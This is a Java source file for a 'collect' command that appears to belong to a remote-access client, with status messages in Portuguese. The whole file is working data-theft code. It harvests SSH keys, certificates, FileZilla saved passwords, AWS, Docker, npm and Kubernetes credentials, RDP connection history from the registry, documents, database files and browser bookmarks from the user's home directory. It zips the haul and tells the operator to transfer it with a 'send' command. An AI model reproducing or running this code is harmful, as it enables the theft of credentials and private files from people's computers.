package br.com.introcdc.connect.client.commands.security;

import br.com.introcdc.connect.client.command.ClientCommand;

import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

public class ClientCommandDataCollect extends ClientCommand {

    private static final long MAX_FILE_SIZE = 50 * 1024 * 1024; // 50 MB
    private static final long MAX_TOTAL_SIZE = 200 * 1024 * 1024; // 200 MB

    private static final String[] DOCUMENT_EXTENSIONS = {
            ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx",
            ".pdf", ".txt", ".csv", ".odt", ".ods", ".odp",
            ".rtf", ".json", ".xml", ".yaml", ".yml", ".md"
    };

    private static final String[] KEY_EXTENSIONS = {
            ".pem", ".key", ".ppk", ".cer", ".crt", ".pfx",
            ".p12", ".jks", ".keystore", ".pub", ".asc"
    };

    private static final String[] CONFIG_EXTENSIONS = {
            ".cfg", ".conf", ".ini", ".properties", ".env",
            ".config", ".toml", ".htaccess"
    };

    private static final String[] DB_EXTENSIONS = {
            ".db", ".sqlite", ".sqlite3", ".mdb", ".accdb", ".sql"
    };

    public ClientCommandDataCollect() {
        super("collect");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        msg("> Coletando dados interessantes do sistema...\n");

        String userHome = System.getProperty("user.home");
        String timestamp = new SimpleDateFormat("yyyyMMdd_HHmmss").format(new Date());
        String zipName = "collect_" + System.getProperty("user.name") + "_" + timestamp + ".zip";

        File tempDir = new File(System.getProperty("java.io.tmpdir"));
        File zipFile = new File(tempDir, zipName);

        List<CollectedFile> collectedFiles = new ArrayList<>();
        long totalSize = 0;

        // SSH Keys
        msg("  [1/8] Coletando chaves SSH...");
        totalSize = collectFromDir(collectedFiles, new File(userHome + "\\.ssh"), "ssh_keys", null, totalSize);

        // Documents
        msg("  [2/8] Coletando documentos...");
        totalSize = scanForFiles(collectedFiles, new File(userHome + "\\Documents"), "documentos", DOCUMENT_EXTENSIONS, 2, totalSize);
        totalSize = scanForFiles(collectedFiles, new File(userHome + "\\Desktop"), "desktop", DOCUMENT_EXTENSIONS, 1, totalSize);

        // Keys and certificates
        msg("  [3/8] Coletando chaves e certificados...");
        totalSize = scanForFiles(collectedFiles, new File(userHome), "chaves", KEY_EXTENSIONS, 3, totalSize);

        // Config files
        msg("  [4/8] Coletando arquivos de configuração...");
        totalSize = scanForFiles(collectedFiles, new File(userHome), "configs", CONFIG_EXTENSIONS, 2, totalSize);

        // Database files
        msg("  [5/8] Coletando bancos de dados...");
        totalSize = scanForFiles(collectedFiles, new File(userHome), "databases", DB_EXTENSIONS, 2, totalSize);

        // Interesting app data
        String appData = System.getenv("APPDATA");
        String localAppData = System.getenv("LOCALAPPDATA");

        // FileZilla configs (plain text passwords!)
        msg("  [6/8] Coletando configurações de apps...");
        if (appData != null) {
            collectSpecificFile(collectedFiles, appData + "\\FileZilla\\sitemanager.xml", "apps/filezilla");
            collectSpecificFile(collectedFiles, appData + "\\FileZilla\\recentservers.xml", "apps/filezilla");
            collectSpecificFile(collectedFiles, appData + "\\.gitconfig", "apps/git");
        }
        if (userHome != null) {
            collectSpecificFile(collectedFiles, userHome + "\\.gitconfig", "apps/git");
            collectSpecificFile(collectedFiles, userHome + "\\.npmrc", "apps/npm");
            collectSpecificFile(collectedFiles, userHome + "\\.docker\\config.json", "apps/docker");
            collectSpecificFile(collectedFiles, userHome + "\\.aws\\credentials", "apps/aws");
            collectSpecificFile(collectedFiles, userHome + "\\.aws\\config", "apps/aws");
            collectSpecificFile(collectedFiles, userHome + "\\.kube\\config", "apps/kubernetes");
        }

        // RDP connection history from registry
        msg("  [7/8] Coletando histórico de conexões...");
        collectRdpHistory(collectedFiles);

        // Browser bookmarks
        msg("  [8/8] Coletando bookmarks...");
        if (localAppData != null) {
            collectSpecificFile(collectedFiles, localAppData + "\\Google\\Chrome\\User Data\\Default\\Bookmarks", "browser/chrome");
            collectSpecificFile(collectedFiles, localAppData + "\\Microsoft\\Edge\\User Data\\Default\\Bookmarks", "browser/edge");
        }

        // Create ZIP
        if (collectedFiles.isEmpty()) {
            msg("> Nenhum arquivo coletado.");
            return;
        }

        msg("\n  Empacotando " + collectedFiles.size() + " arquivo(s)...");

        try (ZipOutputStream zos = new ZipOutputStream(new FileOutputStream(zipFile))) {
            for (CollectedFile cf : collectedFiles) {
                try {
                    zos.putNextEntry(new ZipEntry(cf.zipPath + "/" + cf.file.getName()));
                    try (FileInputStream fis = new FileInputStream(cf.file)) {
                        byte[] buf = new byte[8192];
                        int len;
                        while ((len = fis.read(buf)) != -1) {
                            zos.write(buf, 0, len);
                        }
                    }
                    zos.closeEntry();
                } catch (Exception ignored) {
                }
            }
        }

        StringBuilder report = new StringBuilder();
        report.append("\n> Coleta finalizada!\n");
        report.append("  Arquivos coletados: ").append(collectedFiles.size()).append("\n");
        report.append("  Tamanho total: ").append(formatSize(totalSize)).append("\n");
        report.append("  ZIP criado em: ").append(zipFile.getAbsolutePath()).append("\n");
        report.append("  Tamanho do ZIP: ").append(formatSize(zipFile.length())).append("\n\n");

        report.append("  Conteúdo:\n");
        String lastCategory = "";
        for (CollectedFile cf : collectedFiles) {
            if (!cf.zipPath.equals(lastCategory)) {
                report.append("    [").append(cf.zipPath).append("]\n");
                lastCategory = cf.zipPath;
            }
            report.append("      ").append(cf.file.getName()).append(" (").append(formatSize(cf.file.length())).append(")\n");
        }

        report.append("\n  Use 'send ").append(zipFile.getAbsolutePath()).append("' para transferir o arquivo.");
        msg(report.toString());
    }

    private long collectFromDir(List<CollectedFile> files, File dir, String category, String[] extensions, long currentTotal) {
        if (!dir.exists() || !dir.isDirectory()) return currentTotal;
        File[] contents = dir.listFiles();
        if (contents == null) return currentTotal;

        for (File f : contents) {
            if (currentTotal >= MAX_TOTAL_SIZE) break;
            if (f.isFile() && f.length() < MAX_FILE_SIZE && f.length() > 0) {
                if (extensions == null || matchesExtension(f.getName(), extensions)) {
                    files.add(new CollectedFile(f, category));
                    currentTotal += f.length();
                }
            }
        }
        return currentTotal;
    }

    private long scanForFiles(List<CollectedFile> files, File dir, String category, String[] extensions, int maxDepth, long currentTotal) {
        if (!dir.exists() || maxDepth < 0 || currentTotal >= MAX_TOTAL_SIZE) return currentTotal;
        File[] contents = dir.listFiles();
        if (contents == null) return currentTotal;

        for (File f : contents) {
            if (currentTotal >= MAX_TOTAL_SIZE) break;
            if (f.isFile() && f.length() < MAX_FILE_SIZE && f.length() > 0 && matchesExtension(f.getName(), extensions)) {
                files.add(new CollectedFile(f, category));
                currentTotal += f.length();
            } else if (f.isDirectory() && maxDepth > 0 && !f.getName().startsWith(".") && !f.getName().equals("node_modules")) {
                currentTotal = scanForFiles(files, f, category, extensions, maxDepth - 1, currentTotal);
            }
        }
        return currentTotal;
    }

    private void collectSpecificFile(List<CollectedFile> files, String path, String category) {
        File f = new File(path);
        if (f.exists() && f.isFile() && f.length() > 0 && f.length() < MAX_FILE_SIZE) {
            files.add(new CollectedFile(f, category));
        }
    }

    private void collectRdpHistory(List<CollectedFile> files) {
        try {
            Process process = Runtime.getRuntime().exec("reg query \"HKCU\\Software\\Microsoft\\Terminal Server Client\\Default\"");
            java.io.BufferedReader reader = new java.io.BufferedReader(new java.io.InputStreamReader(process.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                sb.append(line).append("\n");
            }
            process.waitFor();

            if (sb.length() > 0) {
                File temp = File.createTempFile("rdp_history_", ".txt");
                temp.deleteOnExit();
                java.nio.file.Files.write(temp.toPath(), sb.toString().getBytes());
                files.add(new CollectedFile(temp, "rdp_history"));
            }
        } catch (Exception ignored) {
        }
    }

    private boolean matchesExtension(String name, String[] extensions) {
        String lower = name.toLowerCase();
        for (String ext : extensions) {
            if (lower.endsWith(ext)) return true;
        }
        return false;
    }

    private String formatSize(long bytes) {
        if (bytes < 1024) return bytes + " B";
        if (bytes < 1024 * 1024) return String.format("%.1f KB", bytes / 1024.0);
        if (bytes < 1024L * 1024 * 1024) return String.format("%.1f MB", bytes / (1024.0 * 1024));
        return String.format("%.1f GB", bytes / (1024.0 * 1024 * 1024));
    }

    private static class CollectedFile {
        final File file;
        final String zipPath;

        CollectedFile(File file, String zipPath) {
            this.file = file;
            this.zipPath = zipPath;
        }
    }
}
